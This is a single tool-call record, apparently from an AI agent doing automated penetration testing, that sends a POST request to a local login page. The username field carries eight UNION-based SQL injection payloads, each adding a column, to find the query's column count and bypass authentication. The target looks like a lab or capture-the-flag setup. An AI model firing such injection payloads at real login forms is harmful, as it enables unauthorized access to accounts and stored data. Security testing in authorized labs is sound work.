# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"username={{params(u)}}\u0026password=zzz\u0026submit=submit","concurrent":4,"content-type":"application/x-www-form-urlencoded","fuzztag":true,"keyword":"Success","max-body-size":512,"max-requests":8,"method":"POST","redirect-times":0,"url":"http://127.0.0.1:32827/index.php","variables":{"u":["admin' UNION SELECT 'zzz'-- -","admin' UNION SELECT 'zzz','zzz'-- -","admin' UNION SELECT 'zzz','zzz','zzz'-- -","admin' UNION SELECT 'zzz','zzz','zzz','zzz'-- -","admin' UNION SELECT 'zzz','zzz','zzz','zzz','zzz'-- -","admin' UNION SELECT 'zzz','zzz','zzz','zzz','zzz','zzz'-- -","admin' UNION SELECT 'zzz','zzz','zzz','zzz','zzz','zzz','zzz'-- -","admin' UNION SELECT 'zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz'-- -"]}},"identifier":"sqli_union_colcount"}
```

